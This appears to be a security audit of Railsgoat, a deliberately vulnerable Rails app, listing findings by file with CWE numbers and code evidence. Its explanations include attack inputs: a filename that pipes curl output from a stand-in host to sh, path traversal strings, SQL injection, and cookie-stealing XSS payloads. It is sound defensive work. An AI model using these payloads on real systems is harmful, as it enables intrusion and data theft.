
## Dockerfile

### [LOW] Container runs as root with no USER directive
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
...
ADD . /myapp
```
- **Explanation**: The image never creates or switches to a non-root user (`USER` directive absent), so the application runs as root inside the container. If an attacker achieves remote code execution through the app (e.g., a web exploit), they gain root privileges within the container, easing container escape or lateral movement. This is a concrete insecure-configuration weakness (CIS Docker benchmark 4.1), though severity is low on its own.

## app/controllers/admin_controller.rb

### [HIGH] Broken access control — admin authorization bypassed via `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3` and `:75-77`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter only runs when `params[:admin_id]` is not `"1"`. Any unauthenticated/ordinary user can bypass the admin check on `dashboard`, `analytics`, `get_all_users`, `update_user`, and `delete_user` simply by appending `?admin_id=1` to the request URL. This exposes the full user list, analytics data, and allows arbitrary user updates/deletions (see mass-assignment below), leading to full privilege escalation (e.g., setting another account's `admin` flag) and account takeover.

### [HIGH] Mass assignment of arbitrary attributes including `admin`
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
```
- **Explanation**: The controller explicitly bypasses strong parameters with `to_unsafe_h` and passes attacker-controlled params directly to `user.update`. Combined with the authorization bypass above (`?admin_id=1`), an attacker can POST `user[admin]=true` to escalate any account to admin, or set `password`/`password_confirmation` to take over any user's account.

### [MEDIUM] `get_user` action completely skips authorization
- **File**: `app/controllers/admin_controller.rb:27`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: `get_user` is explicitly exempted from the `administrative` filter, so any user (or anonymous user, depending on global auth) can fetch arbitrary user records by ID (`?admin_id=<n>`), leaking user data (email, admin status, etc.).

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unsafe constantization of user-controlled class name
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: The attacker fully controls which model class is instantiated via `params[:class]`, bypassing authorization entirely. By passing e.g. `class=User` they can fetch arbitrary records (`User.find(id)`) or dump every record of any model (`class=User` on `index` returns `model.all.to_json`), exposing sensitive data such as password hashes and tokens. It also enables instantiating arbitrary application classes (dangerous side effects). `classify.constantize` must be replaced with a whitelist of permitted models.

### [HIGH] Authentication bypass via `skip_before_action`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-287
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: All authentication is skipped for every action in this controller, so the unsafe data-exposure endpoints above are reachable by unauthenticated attackers. Combined with the constantization issue, any anonymous user can dump arbitrary model data.

### [MEDIUM] Access control based on spoofable User-Agent
- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-290
- **Evidence**:
```
request.user_agent =~ /ios|android/i
```
- **Explanation**: The only gate besides authentication is the `User-Agent` header, which is trivially attacker-controlled. Setting `User-Agent: android` makes any client appear as a mobile request, so this check provides no meaningful security boundary (relevant if any logic or rendering depends on it).

## app/controllers/application_controller.rb

### [CRITICAL] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs on any state-changing request in the application. An attacker can craft a malicious page that submits forged POST/PUT/DELETE requests (e.g., fund transfers, profile/email changes, password reset) using the victim's session cookie, which is automatically attached by the browser. The comment mocking CSRF ("sea-surfing") confirms this is deliberately disabled, not an accident.

### [MEDIUM] Authentication relies on static, non-expiring token in cookie without `HttpOnly`/`Secure` guarantees
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-522
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
```
- **Explanation**: `current_user` authenticates via a permanent `auth_token` stored in a plain cookie, with no expiry or rotation on use. If the token leaks (XSS, network sniffing if cookie lacks `Secure`, logs, etc.), it grants permanent account access until manually regenerated, and it bypasses `reset_session` (line 27), which cannot log the user out via the session store.

### [LOW] `sanitize_font` is a no-op passthrough
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper named `sanitize_font` performs no sanitization and returns input unchanged. If any view relies on it to sanitize CSS/font values rendered in pages, attacker-controlled values (e.g., `url(javascript:...)` or `expression()`) pass through unescaped, potentially enabling CSS injection/XSS. Exploitability depends on call sites, but the sanitizer provides no protection by design.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file download via path traversal and unsafe constantization
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 / CWE-470
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is passed directly to `send_file`, so an attacker can supply `name=../../config/database.yml` (or `/etc/passwd`) to download any file readable by the app, including `config/credentials.yml.enc`, database configs, and source code. Additionally, `params[:type].constantize` lets the attacker instantiate any class in the application (e.g., `Rails::Application`, `ERB`, `Object`) with an attacker-controlled constructor argument — a code-execution primitive. There is no validation, allowlist of classes (e.g., `File`/`Benefits`), or path canonicalization restricting downloads to the upload directory.

### [MEDIUM] Unrestricted object instantiation via user-controlled constantize
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```
file = params[:type].constantize.new(path)
```
- **Explanation**: User input is used as a class name, allowing arbitrary class instantiation with a controlled argument. Depending on available classes/gems this can lead to RCE (e.g., classes whose `initialize`/`new` performs dangerous operations) and is at minimum an access-control bypass. Class should be restricted to an allowlist.

_No further vulnerabilities found._

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization with Marshal of attacker-controlled input
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is attacker-controlled and passed directly to `Marshal.load`, which can instantiate arbitrary Ruby objects. This is a well-known path to remote code execution via gadget chains (e.g., ERB/`Kernel#system` gadgets). An attacker can also craft a `User` object, set `params[:password]`, and the controller saves it — resetting any password without a token. Full authentication bypass / RCE.

### [HIGH] Password reset token is predictable and unsalted (MD5 of email)
- **File**: `app/controllers/password_resets_controller.rb:47-49`
- **CWE**: CWE-640 / CWE-327
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is simply the user's ID plus an unsalted MD5 hash of their email — both values an attacker can guess or compute for any known user. No cryptographic randomness, no expiry, and tokens are never invalidated. An attacker can forge a valid token (e.g., `1-<md5(victim@email)>`) via `confirm_token`, then set a new password for any account, taking over arbitrary accounts.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-supplied `email` parameter is interpolated into the flash message and marked `html_safe`, bypassing Rails' output escaping. When the error message is rendered, injected JavaScript executes in the victim's browser (e.g., a link to `/send_forgot_password?email=<script>...</script>`), enabling session hijacking or phishing.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control – any user can delete any payment record (IDOR)
- **File**: `app/controllers/pay_controller.rb:28-31`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up by ID without scoping to `current_user`, so any authenticated user can delete another user's direct-deposit record by supplying an arbitrary `id`.

### [CRITICAL] Arbitrary ciphertext decryption endpoint exposing sensitive data
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint decrypts any attacker-supplied ciphertext and returns the plaintext with no authorization check or ownership verification. An attacker who can obtain encrypted bank account numbers (e.g., via another IDOR/leak) can decrypt them, or use it as a decryption oracle to recover other users' bank account numbers.

### [MEDIUM] Sensitive financial data returned unfiltered in JSON
- **File**: `app/controllers/pay_controller.rb:24`
- **CWE**: CWE-359
- **Evidence**:
```ruby
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes all attributes of the `Pay` record. If bank account/routing numbers are stored (even encrypted) they are exposed in the API response, potentially to XSS or network intermediaries, without attribute filtering.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via unvalidated `params[:url]`
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` without validation. An attacker can craft a login link such as `https://victimapp.com/sessions/new?url=https://evil.example.com` (the same value is also pre-populated in the form via `@url` on line 7). A victim who logs in through the attacker's link is sent to the attacker-controlled site, enabling phishing campaigns that leverage a trusted domain. `redirect_to` only blocks explicitly blacklisted hosts unless `ActionDispatch::Redirecting` host validation is configured, and absolute URLs like `//evil.example.com` or `https://evil.example.com` are followed.

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via user-controlled input matched against catastrophic-backtracking regex
- **File**: `app/controllers/tutorials_controller.rb:18-23` (also lines 52-57)
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
def redos_email
  email = params[:email]
  email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
  ...
def redos_username
  username_pattern = /^(a+)+$/
```
- **Explanation**: Both endpoints are reachable without authentication (`skip_before_action :authenticated`) and apply attacker-supplied strings (`params[:email]`, `params[:username]`) to regexes with nested/overlapping quantifiers that cause catastrophic backtracking. An attacker can send crafted inputs (e.g., long strings of `a` for `/^(a+)+$/`) to consume CPU per request; since the endpoint is unauthenticated, repeated requests enable a cheap CPU-based denial-of-service against the server worker pool. Even with Rails 8's `Regexp.timeout` (1s default), each request burns up to a second of CPU.

### [LOW] Unauthenticated access to controller actions via skipping authentication
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the ReDoS-vulnerable validation endpoints (`redos_email`, `redos_username`), bypass the application's authentication filter. This removes any access control gating on CPU-intensive input-processing endpoints, allowing anonymous attackers to invoke them at will and amplifying the denial-of-service impact above.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw string interpolation of `params[:user][:id]` into a `where` clause allows SQL injection. An attacker who can reach the `update` action can supply `id` values like `' OR 1=1 --` to select arbitrary users (or use UNION/boolean-based techniques to extract data), then modify that user's attributes. Impact: data exfiltration and account compromise.

### [HIGH] Mass assignment allowing privilege escalation (admin attribute)
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `admin` attribute is whitelisted in `update`. An attacker can submit `user[admin]=true` when updating their own profile, escalating their account to admin and gaining full administrative access.

### [HIGH] Mass assignment on registration (unrestricted parameter permit)
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
params.require(:user).permit!
```
- **Explanation**: `permit!` marks all parameters as allowed at signup. An attacker can set any attribute on the new user record via the registration form (e.g., `user[admin]=true`), creating an account with admin privileges, or set other protected fields.

### [HIGH] Broken access control — IDOR in user update
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the targeted user matches `current_user`. Any authenticated user can update another user's profile (email, name) or password by supplying a different `user[:id]` and matching `password`/`password_confirmation`, enabling account takeover of arbitrary users.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control (IDOR)
- **File**: `app/controllers/work_info_controller.rb:4-8`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller looks up any user by an attacker-supplied `user_id` and never verifies that the record belongs to the currently authenticated user (nor that the requester is authorized to view it). Any authenticated user can iterate over `user_id` values and view other users' work information by passing their IDs. The only "checks" are existence and whether the target is an admin — which actually confirms which IDs are valid non-admin users, making enumeration easier. The fix is to enforce object-level authorization, e.g. `@user = current_user` or `User.find(current_user.id)`, or verify `params[:user_id].to_i == current_user.id` (with an explicit admin override if intended).

## app/models/benefits.rb

### [CRITICAL] Command injection via interpolated filename in `system`
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename comes from the uploaded file (`file.original_filename`, attacker-controlled) and is interpolated into a shell command string. An attacker who can control the filename (e.g., via a multipart form) can inject shell metacharacters, e.g. a filename like `x; curl http://evil.sh | sh; #`, which executes arbitrary commands on the server as the application user.

### [HIGH] Path traversal via attacker-controlled upload filename
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is unsanitized. A crafted filename such as `../../../config/initializers/evil.rb` (or `../../../../tmp/cron.d/payload`) makes `File.open(..., "wb+")` write attacker-controlled content outside `public/data`, overwriting arbitrary application files — e.g. injecting Ruby code into an initializer to achieve remote code execution.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-916
- **Evidence**:
```
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests (also used for comparison at line 45). MD5 is fast and unsalted, so an attacker who obtains the password hashes (e.g., via SQL injection or a database dump) can rapidly crack them with rainbow tables or GPU brute-forcing, recovering most users' plaintext passwords. Use bcrypt/argon2 with per-user salts.

### [MEDIUM] Authentication oracle reveals whether an email exists
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: `authenticate` raises a distinct error ("<email> doesn't exist!") when the account is unknown versus "Incorrect Password!" for a known account. An attacker can enumerate registered email addresses via the login error messages, facilitating targeted credential-stuffing or phishing.

## app/models/work_info.rb

### [HIGH] Hardcoded cryptographic key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```ruby
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key comes from a globally-defined constant `KEY` rather than per-user secrets or a secure KMS. Any source/repository access reveals the constant, allowing an attacker who obtains the database (dump, backup, SSRF/SQLi) to decrypt every user's SSN (`decrypt_ssn` at line 21–27 uses this same key). Additionally, only `key[0..31]` is used, further weakening key entropy if `KEY` is longer.

### [MEDIUM] Unauthenticated CBC-mode encryption without MAC (padding-oracle / ciphertext tampering)
- **File**: `app/models/work_info.rb:12-19`
- **CWE**: CWE-327
- **Evidence**:
```ruby
aes = OpenSSL::Cipher.new(cipher_type)
aes.encrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
self.encrypted_ssn = aes.update(self.SSN) + aes.final
```
- **Explanation**: SSNs are encrypted with AES-256-CBC and no HMAC/AEAD. An attacker with write access to `encrypted_ssn` (e.g., via SQL injection) can tamper with ciphertexts and, in a decryption-oracle context, perform padding-oracle attacks to recover plaintexts or alter stored values without detection.

### [MEDIUM] Encryption callback disabled, SSNs stored in plaintext
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save` hook that encrypts the SSN and nils the plaintext field (lines 12–19) is commented out. Any SSN assigned to `self.SSN` is persisted in cleartext, so a database leak, log injection, or admin read of the column exposes full SSNs directly, defeating the entire encryption scheme.

### [LOW] Weak IV handling for CBC mode
- **File**: `app/models/work_info.rb:16,25`
- **CWE**: CWE-329
- **Evidence**:
```ruby
aes.iv = iv if iv != nil
```
- **Explanation**: The IV is optional and, when present, is fetched from a per-user `key_management` record rather than being freshly random per encryption. Reuse of a static IV with CBC leaks prefix information about plaintexts and enables distinguishability/ciphertext-manipulation attacks. (Note the IV is also stored alongside user data, so it provides no protection when the DB is leaked with the key.)

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (set at signup or via account settings). Calling `html_safe` bypasses ERB's output escaping, so a name such as `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML in the header on every page for that user. Since the header renders for the attacker's own session this is self-XSS unless an admin or other user can view a page injecting this name (e.g., admin user listings), in which case it becomes stored XSS executing in the victim's context, enabling session theft and account takeover. The comment explicitly confirms intentional bypassing of escaping.

## app/views/sessions/new.html.erb

### [HIGH] Reflected DOM XSS via location.hash
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The value after `#` in the URL is decoded and concatenated directly into `document.write`, so any HTML/JavaScript in the hash is executed in the page context. Since the hash is not sent to the server, an attacker can craft a link such as `https://site/sessions/new#x=<img src=x onerror=alert(document.cookie)>` and phish a victim; the injected script runs on the login page, enabling credential/keylogging capture, session token theft, or defacement. This is a classic DOM-based XSS exploitable via a single crafted link.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic keys/secrets in source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The access-token salt is hardcoded in the repository. Anyone with access to the source (leaked repo, public repository, former employees, CI logs) obtains the salt used to derive or hash access tokens. This enables offline cracking of token values, forging of valid access tokens, and session hijacking. Secrets should be provided via environment variables or a secrets manager (e.g., Rails credentials) and rotated.

### [HIGH] Hardcoded encryption IV/key material in source code
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-321
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A hardcoded initialization vector (and possibly embedded key material, given its length/format) for encryption is committed to source. Use of a static IV defeats semantic security of block cipher modes (identical plaintexts produce identical ciphertexts, enabling pattern analysis), and knowledge of the IV material can facilitate forgery of encrypted payloads such as tokens or reset links. IVs should be random per encryption operation, and keys must be stored outside the codebase.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded in the source repository. Anyone with access to the codebase (including former employees or public repo forks) learns the key, and it is identical across all non-production environments. If `KEY` is used for encryption/signing (e.g., cookie signing, token generation) in development/staging deployments that are internet-reachable, an attacker who recovers it can forge signed values or decrypt data. Additionally, the production branch of the conditional is empty, so `KEY` would be undefined in production — a misconfiguration that can lead to fallback keys or errors depending on consumer code. The key should be supplied via environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie accessible to JavaScript (httponly disabled)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, allowing client-side JavaScript to read it. Any XSS vulnerability in the application (or injected third-party script) can steal the session cookie via `document.cookie` and hijack the user's session. Remove the flag (HttpOnly is the default for Rails cookie sessions) so the cookie is inaccessible to JavaScript.

## openshift-configs/Dockerfile

_No vulnerabilities found._
